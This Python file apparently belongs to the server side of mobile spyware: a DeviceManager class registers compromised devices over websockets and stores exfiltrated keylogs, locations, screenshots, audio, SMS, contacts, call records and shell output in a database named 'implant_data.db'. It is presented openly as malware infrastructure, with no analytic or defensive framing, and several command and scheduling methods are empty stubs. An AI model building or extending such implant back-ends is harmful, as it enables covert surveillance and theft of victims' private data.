import os
import sqlite3
import json
import asyncio
import logging
from datetime import datetime, timezone
from typing import Dict, Any

log = logging.getLogger('DeviceMgr')

class DeviceManager:
    def __init__(self, crypto):
        self.crypto = crypto
        self.devices: Dict[str, Any] = {}
        self.ws_connections: Dict[str, Any] = {}
        self.data_store: Dict[str, list] = {
            "keylogs": [], "location": [], "screenshots": [],
            "audio": [], "files": [], "sms": [], "contacts": [],
            "calls": [], "shell_output": []
        }
        self.db_path = "database/implant_data.db"
        self._init_db()

    def _init_db(self):
        os.makedirs("database", exist_ok=True)
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.execute('''CREATE TABLE IF NOT EXISTS devices
                     (device_id TEXT PRIMARY KEY, model TEXT, sdk INTEGER,
                      first_seen TEXT, last_seen TEXT, privilege TEXT,
                      capabilities TEXT)''')
        c.execute('''CREATE TABLE IF NOT EXISTS exfiltrated_data
                     (id INTEGER PRIMARY KEY AUTOINCREMENT,
                      device_id TEXT, data_type TEXT, data TEXT,
                      timestamp TEXT)''')
        conn.commit()
        conn.close()

    def register_device(self, handshake, ws):
        device_id = handshake["device_id"]
        self.devices[device_id] = handshake
        self.ws_connections[device_id] = ws
        log.info(f"Registered device: {device_id}")

    def get_device_summary(self):
        return list(self.devices.values())

    def queue_command(self, device_id, command):
        log.info(f"Queued command for {device_id}: {command['type']}")
        return True

    def store_data(self, device_id, data_type, data):
        log.info(f"Storing {data_type} for {device_id}")
        if data_type in self.data_store:
            self.data_store[data_type].append({"device_id": device_id, "data": data, "timestamp": datetime.now(timezone.utc).isoformat()})

    def get_stats(self):
        return {"devices": len(self.devices)}
    
    def get_all_devices(self):
        return self.devices

    def get_command_history(self, device_id, limit):
        return []

    def get_scheduled_tasks(self):
        return []

    def update_task_last_run(self, task_id):
        pass
